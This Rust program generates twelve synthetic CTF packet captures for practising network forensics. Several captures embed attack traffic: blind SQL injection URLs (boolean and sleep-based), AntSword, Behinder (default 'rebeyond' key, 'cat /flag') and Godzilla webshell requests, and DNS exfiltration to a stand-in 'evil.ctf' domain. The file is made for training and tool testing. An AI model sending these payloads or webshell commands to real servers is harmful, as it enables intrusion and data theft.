//! Deterministic generator for 12 realistic CTF demo captures under `samples/`.

use std::fs;
use std::path::Path;

use edgetools_pcap_ctf_rs::crypto::{aes128_ecb_encrypt, base64_encode, hex_encode, md5_hex};
use edgetools_pcap_ctf_rs::deflate::{crc32_ieee, gzip_stored};

fn eth_ipv4_tcp(src: [u8; 4], dst: [u8; 4], sp: u16, dp: u16, seq: u32, ack: u32, flags: u8, ttl: u8, payload: &[u8]) -> Vec<u8> {
    let mut p = Vec::with_capacity(54 + payload.len());
    p.extend_from_slice(&[0x00, 0x11, 0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88, 0x99, 0xaa, 0xbb]);
    p.extend_from_slice(&0x0800u16.to_be_bytes());
    let iplen = (40 + payload.len()) as u16;
    p.extend_from_slice(&[0x45, 0x00]);
    p.extend_from_slice(&iplen.to_be_bytes());
    p.extend_from_slice(&1u16.to_be_bytes());
    p.extend_from_slice(&0u16.to_be_bytes());
    p.extend_from_slice(&[ttl, 6, 0, 0]);
    p.extend_from_slice(&src);
    p.extend_from_slice(&dst);
    p.extend_from_slice(&sp.to_be_bytes());
    p.extend_from_slice(&dp.to_be_bytes());
    p.extend_from_slice(&seq.to_be_bytes());
    p.extend_from_slice(&ack.to_be_bytes());
    p.extend_from_slice(&[0x50, flags, 0xff, 0xff, 0, 0, 0, 0]);
    p.extend_from_slice(payload);
    p
}

fn eth_ipv4_udp(src: [u8; 4], dst: [u8; 4], sp: u16, dp: u16, payload: &[u8]) -> Vec<u8> {
    let mut p = Vec::with_capacity(42 + payload.len());
    p.extend_from_slice(&[0; 12]);
    p.extend_from_slice(&0x0800u16.to_be_bytes());
    let iplen = (28 + payload.len()) as u16;
    p.extend_from_slice(&[0x45, 0x00]);
    p.extend_from_slice(&iplen.to_be_bytes());
    p.extend_from_slice(&[0, 2, 0, 0, 64, 17, 0, 0]);
    p.extend_from_slice(&src);
    p.extend_from_slice(&dst);
    p.extend_from_slice(&sp.to_be_bytes());
    p.extend_from_slice(&dp.to_be_bytes());
    p.extend_from_slice(&((8 + payload.len()) as u16).to_be_bytes());
    p.extend_from_slice(&[0, 0]);
    p.extend_from_slice(payload);
    p
}

fn eth_ipv4_icmp(src: [u8; 4], dst: [u8; 4], itype: u8, seq: u16, ttl: u8, payload: &[u8]) -> Vec<u8> {
    let mut p = Vec::with_capacity(42 + payload.len());
    p.extend_from_slice(&[0; 12]);
    p.extend_from_slice(&0x0800u16.to_be_bytes());
    let iplen = (28 + payload.len()) as u16;
    p.extend_from_slice(&[0x45, 0x00]);
    p.extend_from_slice(&iplen.to_be_bytes());
    p.extend_from_slice(&[0, 3, 0, 0, ttl, 1, 0, 0]);
    p.extend_from_slice(&src);
    p.extend_from_slice(&dst);
    p.extend_from_slice(&[itype, 0, 0, 0, 0, 1]);
    p.extend_from_slice(&seq.to_be_bytes());
    p.extend_from_slice(payload);
    p
}

fn pcap_le(linktype: u32, pkts: &[(u32, u32, Vec<u8>)]) -> Vec<u8> {
    let mut out = Vec::new();
    out.extend_from_slice(&0xa1b2c3d4u32.to_le_bytes());
    out.extend_from_slice(&2u16.to_le_bytes());
    out.extend_from_slice(&4u16.to_le_bytes());
    out.extend_from_slice(&0i32.to_le_bytes());
    out.extend_from_slice(&0u32.to_le_bytes());
    out.extend_from_slice(&65535u32.to_le_bytes());
    out.extend_from_slice(&linktype.to_le_bytes());
    for (s, us, b) in pkts {
        out.extend_from_slice(&s.to_le_bytes());
        out.extend_from_slice(&us.to_le_bytes());
        out.extend_from_slice(&(b.len() as u32).to_le_bytes());
        out.extend_from_slice(&(b.len() as u32).to_le_bytes());
        out.extend_from_slice(b);
    }
    out
}

fn pcapng_le(linktype: u16, pkts: &[(u64, Vec<u8>)]) -> Vec<u8> {
    let mut out = Vec::new();
    out.extend_from_slice(&0x0a0d0d0au32.to_le_bytes());
    out.extend_from_slice(&28u32.to_le_bytes());
    out.extend_from_slice(&0x1a2b3c4du32.to_le_bytes());
    out.extend_from_slice(&1u16.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&(-1i64).to_le_bytes());
    out.extend_from_slice(&28u32.to_le_bytes());

    out.extend_from_slice(&1u32.to_le_bytes());
    out.extend_from_slice(&20u32.to_le_bytes());
    out.extend_from_slice(&linktype.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&65535u32.to_le_bytes());
    out.extend_from_slice(&20u32.to_le_bytes());

    for (ts_us, b) in pkts {
        let pad = (4 - (b.len() % 4)) % 4;
        let blen = (32 + b.len() + pad) as u32;
        out.extend_from_slice(&6u32.to_le_bytes());
        out.extend_from_slice(&blen.to_le_bytes());
        out.extend_from_slice(&0u32.to_le_bytes());
        out.extend_from_slice(&((ts_us >> 32) as u32).to_le_bytes());
        out.extend_from_slice(&(*ts_us as u32).to_le_bytes());
        out.extend_from_slice(&(b.len() as u32).to_le_bytes());
        out.extend_from_slice(&(b.len() as u32).to_le_bytes());
        out.extend_from_slice(b);
        out.resize(out.len() + pad, 0);
        out.extend_from_slice(&blen.to_le_bytes());
    }
    out
}

fn minimal_zip(filename: &str, content: &[u8]) -> Vec<u8> {
    let crc = crc32_ieee(content);
    let fn_b = filename.as_bytes();
    let mut z = Vec::new();
    // Local file header
    z.extend_from_slice(&[0x50, 0x4b, 0x03, 0x04, 20, 0, 0, 0, 0, 0, 0, 0, 0, 0]);
    z.extend_from_slice(&crc.to_le_bytes());
    z.extend_from_slice(&(content.len() as u32).to_le_bytes());
    z.extend_from_slice(&(content.len() as u32).to_le_bytes());
    z.extend_from_slice(&(fn_b.len() as u16).to_le_bytes());
    z.extend_from_slice(&0u16.to_le_bytes());
    z.extend_from_slice(fn_b);
    z.extend_from_slice(content);
    let cd_off = z.len() as u32;
    // Central directory header
    z.extend_from_slice(&[0x50, 0x4b, 0x01, 0x02, 20, 0, 20, 0, 0, 0, 0, 0, 0, 0, 0, 0]);
    z.extend_from_slice(&crc.to_le_bytes());
    z.extend_from_slice(&(content.len() as u32).to_le_bytes());
    z.extend_from_slice(&(content.len() as u32).to_le_bytes());
    z.extend_from_slice(&(fn_b.len() as u16).to_le_bytes());
    z.extend_from_slice(&[0; 12]);
    z.extend_from_slice(&0u32.to_le_bytes());
    z.extend_from_slice(fn_b);
    let cd_size = (z.len() as u32) - cd_off;
    // EOCD
    z.extend_from_slice(&[0x50, 0x4b, 0x05, 0x06, 0, 0, 0, 0]);
    z.extend_from_slice(&1u16.to_le_bytes());
    z.extend_from_slice(&1u16.to_le_bytes());
    z.extend_from_slice(&cd_size.to_le_bytes());
    z.extend_from_slice(&cd_off.to_le_bytes());
    z.extend_from_slice(&0u16.to_le_bytes());
    z
}

fn minimal_png() -> Vec<u8> {
    vec![0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 0, b'I', b'E', b'N', b'D', 0xae, 0x42, 0x60, 0x82]
}

fn add_http_txn(pkts: &mut Vec<(u32, u32, Vec<u8>)>, sp: u16, req_ts_us: u64, res_ts_us: u64, req: &[u8], res: &[u8]) {
    let mut seq_c = 1u32;
    let mut seq_s = 1u32;
    pkts.push(((req_ts_us / 1_000_000) as u32, (req_ts_us % 1_000_000) as u32, eth_ipv4_tcp([10, 0, 0, 1], [10, 0, 0, 2], sp, 80, seq_c, 0, 0x02, 64, b"")));
    seq_c += 1;
    pkts.push(((req_ts_us / 1_000_000) as u32, (req_ts_us % 1_000_000) as u32, eth_ipv4_tcp([10, 0, 0, 2], [10, 0, 0, 1], 80, sp, seq_s, seq_c, 0x12, 64, b"")));
    seq_s += 1;
    pkts.push(((req_ts_us / 1_000_000) as u32, (req_ts_us % 1_000_000) as u32, eth_ipv4_tcp([10, 0, 0, 1], [10, 0, 0, 2], sp, 80, seq_c, seq_s, 0x18, 64, req)));
    seq_c += req.len() as u32;
    pkts.push(((res_ts_us / 1_000_000) as u32, (res_ts_us % 1_000_000) as u32, eth_ipv4_tcp([10, 0, 0, 2], [10, 0, 0, 1], 80, sp, seq_s, seq_c, 0x18, 64, res)));
}

fn dns_query_pkt(tx: u16, qname: &str) -> Vec<u8> {
    let mut d = vec![(tx >> 8) as u8, tx as u8, 0x01, 0x00, 0, 1, 0, 0, 0, 0, 0, 0];
    for lbl in qname.split('.') {
        d.push(lbl.len() as u8);
        d.extend_from_slice(lbl.as_bytes());
    }
    d.extend_from_slice(&[0, 0, 1, 0, 1]);
    d
}

fn usbpcap_interrupt(ep: u8, payload: &[u8]) -> Vec<u8> {
    let mut p = vec![0u8; 27];
    p[0..2].copy_from_slice(&27u16.to_le_bytes());
    p[21] = ep;
    p[22] = 0x01; // interrupt
    p[23..27].copy_from_slice(&(payload.len() as u32).to_le_bytes());
    p.extend_from_slice(payload);
    p
}

fn usbmon64_interrupt(ep: u8, payload: &[u8]) -> Vec<u8> {
    let mut p = vec![0u8; 64];
    p[8] = b'C';
    p[9] = 1; // interrupt
    p[10] = ep;
    p[32..36].copy_from_slice(&(payload.len() as u32).to_le_bytes());
    p.extend_from_slice(payload);
    p
}

fn char_to_hid(c: char) -> (u8, u8) {
    match c {
        'a'..='z' => (0, 0x04 + (c as u8 - b'a')),
        'A'..='Z' => (0x02, 0x04 + (c as u8 - b'A')),
        '1'..='9' => (0, 0x1e + (c as u8 - b'1')),
        '0' => (0, 0x27),
        '!' => (0x02, 0x1e),
        '_' => (0x02, 0x2d),
        '{' => (0x02, 0x2f),
        '}' => (0x02, 0x30),
        '\x08' => (0, 0x2a), // Backspace
        _ => (0, 0x2c),
    }
}

fn main() {
    let dir = Path::new("samples");
    fs::create_dir_all(dir).unwrap();

    // 01: HTTP gzip + chunked + multipart upload containing PNG & ZIP
    {
        let mut pkts = Vec::new();
        let zip = minimal_zip("secret.txt", b"flag{http_zip_carved_ok}");
        let png = minimal_png();
        let mut mp = Vec::new();
        mp.extend_from_slice(b"--B\r\nContent-Disposition: form-data; name=\"a\"; filename=\"flag.zip\"\r\nContent-Type: application/zip\r\n\r\n");
        mp.extend_from_slice(&zip);
        mp.extend_from_slice(b"\r\n--B\r\nContent-Disposition: form-data; name=\"b\"; filename=\"pic.png\"\r\nContent-Type: image/png\r\n\r\n");
        mp.extend_from_slice(&png);
        mp.extend_from_slice(b"\r\n--B--\r\n");
        let mut req = format!("POST /upload HTTP/1.1\r\nHost: ctf.local\r\nContent-Type: multipart/form-data; boundary=B\r\nContent-Length: {}\r\n\r\n", mp.len()).into_bytes();
        req.extend_from_slice(&mp);
        let gz = gzip_stored(b"Upload accepted: flag{gzip_chunked_ok}");
        let mut res = b"HTTP/1.1 200 OK\r\nContent-Encoding: gzip\r\nTransfer-Encoding: chunked\r\n\r\n".to_vec();
        res.extend_from_slice(format!("{:x}\r\n", gz.len()).as_bytes());
        res.extend_from_slice(&gz);
        res.extend_from_slice(b"\r\n0\r\n\r\n");
        add_http_txn(&mut pkts, 41001, 1_000_000, 1_020_000, &req, &res);
        fs::write(dir.join("01_http_gzip_chunked_upload.pcap"), pcap_le(1, &pkts)).unwrap();
    }

    // 02: HTTP 206 Partial Content Range reassembly (out of order)
    {
        let mut pkts = Vec::new();
        let full = b"PARTIAL_FILE_HEADER::flag{http_206_range_stitched_ok}::END";
        let ranges = [(28usize, 42usize), (0, 14), (42, full.len()), (14, 28)];
        for (idx, (s, e)) in ranges.into_iter().enumerate() {
            let req = format!("GET /secret.txt HTTP/1.1\r\nHost: cdn.ctf\r\nRange: bytes={}-{}\r\n\r\n", s, e - 1);
            let slice = &full[s..e];
            let res = format!("HTTP/1.1 206 Partial Content\r\nContent-Range: bytes {}-{}/{}\r\nContent-Length: {}\r\n\r\n", s, e - 1, full.len(), slice.len());
            let mut rb = res.into_bytes();
            rb.extend_from_slice(slice);
            add_http_txn(&mut pkts, 42000 + idx as u16, 2_000_000 + idx as u64 * 100_000, 2_010_000 + idx as u64 * 100_000, req.as_bytes(), &rb);
        }
        fs::write(dir.join("02_http_range_206_reassembly.pcap"), pcap_le(1, &pkts)).unwrap();
    }

    // 03: Boolean Blind SQLi (binary search reconstructing flag{boolean_sqli_solved})
    {
        let target = "flag{boolean_sqli_solved}";
        let mut pkts = Vec::new();
        let mut port = 43000u16;
        let mut ts = 3_000_000u64;
        for (pos_idx, ch) in target.bytes().enumerate() {
            let pos = pos_idx + 1;
            let (mut lo, mut hi) = (32u8, 126u8);
            while lo < hi {
                let mid = (lo + hi) / 2;
                let is_true = ch > mid;
                let req = format!("GET /item?id=1%20and%20ascii(substr((select%20flag%20from%20flags),{},1))%3E{} HTTP/1.1\r\nHost: sql.ctf\r\n\r\n", pos, mid);
                let body = if is_true { "OK: item found!" } else { "NO" };
                let res = format!("HTTP/1.1 200 OK\r\nContent-Length: {}\r\n\r\n{}", body.len(), body);
                add_http_txn(&mut pkts, port, ts, ts + 10_000, req.as_bytes(), res.as_bytes());
                port += 1;
                ts += 50_000;
                if is_true { lo = mid + 1; } else { hi = mid; }
            }
        }
        fs::write(dir.join("03_blind_sqli_boolean.pcap"), pcap_le(1, &pkts)).unwrap();
    }

    // 04: Time-based Blind SQLi (sleep(2) reconstructing flag{time_sqli_ok})
    {
        let target = "flag{time_sqli_ok}";
        let mut pkts = Vec::new();
        let mut port = 44000u16;
        let mut ts = 4_000_000u64;
        for (pos_idx, ch) in target.bytes().enumerate() {
            let pos = pos_idx + 1;
            for cand in [ch.wrapping_sub(1), ch, ch.wrapping_add(1)] {
                let is_true = cand == ch;
                let req = format!("GET /check?u=if(ascii(substr(flag,{},1))={},sleep(2),0) HTTP/1.1\r\nHost: time.ctf\r\n\r\n", pos, cand);
                let res = "HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok";
                let delay = if is_true { 2_100_000 } else { 20_000 };
                add_http_txn(&mut pkts, port, ts, ts + delay, req.as_bytes(), res.as_bytes());
                port += 1;
                ts += delay + 50_000;
            }
        }
        fs::write(dir.join("04_blind_sqli_time.pcap"), pcap_le(1, &pkts)).unwrap();
    }

    // 05: Webshell AntSword + Behinder (rebeyond AES-128-ECB)
    {
        let mut pkts = Vec::new();
        // AntSword
        let cmd_b64 = base64_encode(b"echo 'flag{antsword_decoded}';");
        let ant_body = format!("@ini_set(\"display_errors\",\"0\");@eval(@base64_decode($_POST[\"z0\"]));&z0=XX{}", cmd_b64);
        let ant_req = format!("POST /ant.php HTTP/1.1\r\nHost: ws.ctf\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: {}\r\n\r\n{}", ant_body.len(), ant_body);
        let ant_res = "HTTP/1.1 200 OK\r\nContent-Length: 22\r\n\r\nflag{antsword_decoded}";
        add_http_txn(&mut pkts, 45001, 5_000_000, 5_020_000, ant_req.as_bytes(), ant_res.as_bytes());

        // Behinder AES-128-ECB with default key md5("rebeyond")[:16]
        let m = md5_hex(b"rebeyond");
        let mut key = [0u8; 16];
        key.copy_from_slice(&m.as_bytes()[..16]);
        let breq_plain = b"<?php system('cat /flag'); ?>";
        let breq_b64 = base64_encode(&aes128_ecb_encrypt(breq_plain, &key));
        let msg_b64 = base64_encode(b"flag{behinder_aes_cracked}");
        let bres_plain = format!("{{\"status\":\"success\",\"msg\":\"{}\"}}", msg_b64);
        let bres_b64 = base64_encode(&aes128_ecb_encrypt(bres_plain.as_bytes(), &key));
        let breq = format!("POST /shell.php HTTP/1.1\r\nHost: ws.ctf\r\nContent-Length: {}\r\n\r\n{}", breq_b64.len(), breq_b64);
        let bres = format!("HTTP/1.1 200 OK\r\nContent-Length: {}\r\n\r\n{}", bres_b64.len(), bres_b64);
        add_http_txn(&mut pkts, 45002, 5_100_000, 5_120_000, breq.as_bytes(), bres.as_bytes());

        fs::write(dir.join("05_webshell_antsword_behinder.pcap"), pcap_le(1, &pkts)).unwrap();
    }

    // 06: Webshell Godzilla (custom key = godzilla_key, 16-hex prefix/suffix + XOR + gzip)
    {
        let mut pkts = Vec::new();
        let m = md5_hex(b"godzilla_key");
        let mut key = [0u8; 16];
        key.copy_from_slice(&m.as_bytes()[..16]);
        let payload = gzip_stored(b"<?php echo 'flag{godzilla_cracked}'; ?>");
        let xored: Vec<u8> = payload.iter().enumerate().map(|(i, &b)| b ^ key[(i + 1) & 15]).collect();
        let res_framed = format!("0123456789abcdef{}fedcba9876543210", base64_encode(&xored));
        let req_b = "pass=payload";
        let req = format!("POST /gz.php HTTP/1.1\r\nHost: gz.ctf\r\nContent-Length: {}\r\n\r\n{}", req_b.len(), req_b);
        let res = format!("HTTP/1.1 200 OK\r\nContent-Length: {}\r\n\r\n{}", res_framed.len(), res_framed);
        add_http_txn(&mut pkts, 46001, 6_000_000, 6_020_000, req.as_bytes(), res.as_bytes());
        fs::write(dir.join("06_webshell_godzilla.pcap"), pcap_le(1, &pkts)).unwrap();
    }

    // 07: DNS hex exfil in PCAPNG with numbered subdomains & duplicate query
    {
        let secret = hex_encode(b"flag{dns_exfil_reassembled}");
        let mut pkts = Vec::new();
        let chunks: Vec<&[u8]> = secret.as_bytes().chunks(12).collect();
        for (i, ch) in chunks.iter().enumerate() {
            let q = format!("{:03}.{}.exfil.evil.ctf", i + 1, std::str::from_utf8(ch).unwrap());
            pkts.push((7_000_000 + i as u64 * 1000, eth_ipv4_udp([10, 0, 0, 5], [8, 8, 8, 8], 55000, 53, &dns_query_pkt(i as u16, &q))));
            if i == 1 {
                // Retransmit duplicate
                pkts.push((7_000_500 + i as u64 * 1000, eth_ipv4_udp([10, 0, 0, 5], [8, 8, 8, 8], 55000, 53, &dns_query_pkt(i as u16, &q))));
            }
        }
        fs::write(dir.join("07_dns_exfil_hex.pcapng"), pcapng_le(1, &pkts)).unwrap();
    }

    // 08: ICMP covert payload + reply echo
    {
        let msg = b"flag{icmp_covert_channel}";
        let mut pkts = Vec::new();
        for (i, ch) in msg.chunks(5).enumerate() {
            pkts.push((8, i as u32 * 1000, eth_ipv4_icmp([10, 0, 0, 1], [10, 0, 0, 9], 8, i as u16, 64, ch)));
            pkts.push((8, i as u32 * 1000 + 200, eth_ipv4_icmp([10, 0, 0, 9], [10, 0, 0, 1], 0, i as u16, 64, ch)));
        }
        fs::write(dir.join("08_icmp_covert_payload_len.pcap"), pcap_le(1, &pkts)).unwrap();
    }

    // 09: USBPcap (LinkType 249) HID Keyboard replay with typo + backspace
    {
        let typed = "flag{Usb_Key_Rxx\x08\x08eplay_2026!}";
        let mut pkts = Vec::new();
        let mut ts = 9_000_000u64;
        for c in typed.chars() {
            let (m, k) = char_to_hid(c);
            pkts.push((ts, usbpcap_interrupt(0x81, &[m, 0, k, 0, 0, 0, 0, 0])));
            ts += 10_000;
            pkts.push((ts, usbpcap_interrupt(0x81, &[0, 0, 0, 0, 0, 0, 0, 0])));
            ts += 10_000;
        }
        fs::write(dir.join("09_usb_keyboard_usbpcap.pcapng"), pcapng_le(249, &pkts)).unwrap();
    }

    // 10: Linux USBMon64 (LinkType 220) HID Mouse drawing "CTF"
    {
        let mut pkts = Vec::new();
        let mut ts = 10u32;
        let mut cur = (0i32, 0i32);
        let mut move_to = |pkts: &mut Vec<(u32, u32, Vec<u8>)>, tx: i32, ty: i32, btn: u8| {
            let steps = 4;
            for s in 1..=steps {
                let nx = cur.0 + (tx - cur.0) * s / steps;
                let ny = cur.1 + (ty - cur.1) * s / steps;
                let dx = (nx - cur.0).clamp(-127, 127) as i8 as u8;
                let dy = (ny - cur.1).clamp(-127, 127) as i8 as u8;
                cur = (cur.0 + dx as i8 as i32, cur.1 + dy as i8 as i32);
                pkts.push((ts, 0, usbmon64_interrupt(0x82, &[btn, dx, dy, 0])));
                ts += 1;
            }
        };
        // Letter 'C'
        move_to(&mut pkts, 40, 20, 0);
        move_to(&mut pkts, 10, 20, 1);
        move_to(&mut pkts, 10, 80, 1);
        move_to(&mut pkts, 40, 80, 1);
        // Letter 'T'
        move_to(&mut pkts, 60, 20, 0);
        move_to(&mut pkts, 100, 20, 1);
        move_to(&mut pkts, 80, 20, 0);
        move_to(&mut pkts, 80, 80, 1);
        // Letter 'F'
        move_to(&mut pkts, 120, 20, 0);
        move_to(&mut pkts, 155, 20, 1);
        move_to(&mut pkts, 120, 20, 0);
        move_to(&mut pkts, 120, 80, 1);
        move_to(&mut pkts, 120, 50, 0);
        move_to(&mut pkts, 148, 50, 1);
        fs::write(dir.join("10_usb_mouse_linux_usbmon.pcap"), pcap_le(220, &pkts)).unwrap();
    }

    // 11: FTP PASV data stream + SMTP MIME base64 attachment
    {
        let mut pkts = Vec::new();
        let ftp_c = b"USER ctf\r\nPASS ftp_s3cr3t\r\nPASV\r\nRETR note.txt\r\nQUIT\r\n";
        let ftp_s = b"220 Ready\r\n331 Password\r\n230 OK\r\n227 Entering Passive Mode (10,0,0,2,195,80)\r\n226 Done\r\n";
        pkts.push((11, 0, eth_ipv4_tcp([10, 0, 0, 1], [10, 0, 0, 2], 51000, 21, 1, 0, 0x18, 64, ftp_c)));
        pkts.push((11, 100, eth_ipv4_tcp([10, 0, 0, 2], [10, 0, 0, 1], 21, 51000, 1, 0, 0x18, 64, ftp_s)));
        // Data port = 195*256 + 80 = 50000
        pkts.push((11, 200, eth_ipv4_tcp([10, 0, 0, 2], [10, 0, 0, 1], 50000, 51001, 1, 0, 0x18, 64, b"flag{ftp_pasv_recovered}")));
        let att_b64 = base64_encode(b"flag{smtp_mime_attachment}");
        let smtp = format!(
            "EHLO a.local\r\nMAIL FROM:<a@ctf>\r\nRCPT TO:<b@ctf>\r\nDATA\r\nContent-Type: multipart/mixed; boundary=\"M\"\r\n\r\n--M\r\nContent-Disposition: attachment; filename=\"secret.txt\"\r\nContent-Transfer-Encoding: base64\r\n\r\n{}\r\n--M--\r\n.\r\n",
            att_b64
        );
        pkts.push((11, 500, eth_ipv4_tcp([10, 0, 0, 1], [10, 0, 0, 3], 51002, 25, 1, 0, 0x18, 64, smtp.as_bytes())));
        fs::write(dir.join("11_ftp_pasv_and_smtp_mime.pcap"), pcap_le(1, &pkts)).unwrap();
    }

    // 12: TTL 2-bit covert + multi-layer (URL -> Base64 -> XOR 0x55)
    {
        let mut pkts = Vec::new();
        let ttl_msg = b"HiCTF!";
        let mut ts = 12_000_000u64;
        for &byte in ttl_msg {
            for shift in [6, 4, 2, 0] {
                let sym = (byte >> shift) & 0x03;
                let ttl = match sym { 0 => 63, 1 => 127, 2 => 191, _ => 255 };
                pkts.push(((ts / 1_000_000) as u32, (ts % 1_000_000) as u32, eth_ipv4_tcp([10, 0, 0, 7], [10, 0, 0, 8], 52000, 9999, 1, 0, 0x18, ttl, b".")));
                ts += 10_000;
            }
        }
        // Multi-layer XOR(0x55) -> Base64 -> URL-encode
        let xored: Vec<u8> = b"flag{covert_master}".iter().map(|b| b ^ 0x55).collect();
        let b64 = base64_encode(&xored);
        let url = b64.replace('+', "%2B").replace('/', "%2F").replace('=', "%3D");
        let req = format!("GET /?x={} HTTP/1.1\r\nHost: multi.ctf\r\n\r\n", url);
        let res = "HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok";
        add_http_txn(&mut pkts, 52001, 13_000_000, 13_010_000, req.as_bytes(), res.as_bytes());
        fs::write(dir.join("12_header_ttl_timing_multilayer.pcap"), pcap_le(1, &pkts)).unwrap();
    }

    println!("Generated 12 CTF demo captures in {}", dir.display());
}
